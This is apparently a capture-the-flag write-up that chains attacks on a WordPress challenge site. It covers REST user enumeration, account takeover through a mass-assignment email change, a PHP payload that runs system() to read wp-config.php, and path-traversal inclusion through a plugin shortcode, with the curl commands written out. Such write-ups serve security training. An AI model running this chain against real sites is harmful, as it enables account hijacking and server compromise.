## 1. Initial Enumeration

We start by identifying the users on the WordPress instance using the REST API.

```bash
curl '<SITE_URL>/wp-json/wp/v2/users'

```

From the output, we identify a target user: **Grant** with **ID: 2**.

Next, we register a new account (`guest@example.com`) to gain a foothold as a low-privileged user. During our exploration, we discovered several interesting legacy endpoints under the `/wp-json/legacy/v1` namespace:

1. `<SITE_URL>/wp-json/legacy/v1/get-token`
2. `<SITE_URL>/wp-json/legacy/v1/change-email`
3. `<SITE_URL>/wp-json/legacy/v1/mailbox`
4. `<SITE_URL>/wp-json/legacy/v1/update-avatar`

---

## 2. Account Takeover via Mass Assignment

To interact with these legacy endpoints, we need a valid **JWT** and a **Nonce**. We can extract the `X-WP-Nonce` from the browser's Developer Tools console while logged in.

### Fetching the JWT

Using our session cookies and the nonce, we request a token:

```bash
curl '<SITE_URL>/wp-json/legacy/v1/get-token' \
    -b 'wordpress_logged_in_...=[COOKIE_DATA]' \
    -H 'X-WP-Nonce: <NONCE_VALUE>'

```

### Exploiting Mass Assignment

The `/change-email` endpoint is vulnerable to **Mass Assignment**. By providing the `ID` parameter in the POST body, we can change the email address of any user ID, not just our own. We will change **Grant's (ID 2)** email to our own (`guest@example.com`).

```bash
curl '<SITE_URL>/wp-json/legacy/v1/change-email' \
    -b 'wordpress_logged_in_...=[COOKIE_DATA]' \
    -H 'X-WP-Nonce: <NONCE_VALUE>' \
    -d 'email=guest@example.com&token=<JWT_TOKEN>&ID=2'

```

### Password Reset

Now that Grant's account is linked to our email:

1. Navigate to `<SITE_URL>/my-account/lost-password/`.
2. Enter Grant's username/email.
3. Check the mailbox for the reset link.
4. Reset the password and log in as **Grant**.

---

## 3. Gaining a Foothold (File Upload)

With elevated privileges, we aim for Remote Code Execution. We prepare a PHP payload disguised as an image named `payload.png.php`. This script searches the `wp-config.php` file for the flag pattern (`BtSCTF`).

**`payload.png.php`:**

```php
<?php
if (!isset($GLOBALS['G'])) {
  $GLOBALS['G'] = 'G';
  echo system('grep BtSCTF /var/www/html/wp-config.php');
}
?>

```

We upload this file using the legacy `update-avatar` endpoint:

```bash
curl '<SITE_URL>/wp-json/legacy/v1/update-avatar' \
    -b 'wordpress_logged_in_...=[GRANT_COOKIE_DATA]' \
    -F 'token=<JWT_TOKEN>' \
    -F 'avatar=@payload.png.php'

```

The server stores the file in the uploads directory (e.g., `/wp-content/uploads/2026/05/payload.png.php`).

---

## 4. Remote Code Execution (CVE-2024-12040)

To execute our PHP code, we exploit **CVE-2024-12040**, a Path Traversal vulnerability in the **WCPCSU** (WP Carousel For Posts and Store) plugin. This vulnerability exists in the `theme` parameter of the `[wcpcsu]` shortcode.

1. Create a new Post or Page.
2. Insert the following shortcode, pointing the `theme` parameter to our uploaded "image" via path traversal:

`[wcpcsu id="1" theme="../../../../../../../../../../../var/www/html/wp-content/uploads/2026/05/payload.png"]`

> **Note:** We omit the `.php` extension in the shortcode because the plugin automatically appends `.php` to the theme path.

### Flag Extraction

Upon viewing or previewing the post, the server processes the shortcode, includes our `payload.png.php` file, and executes the `system()` command. The flag from `wp-config.php` will be rendered on the page.
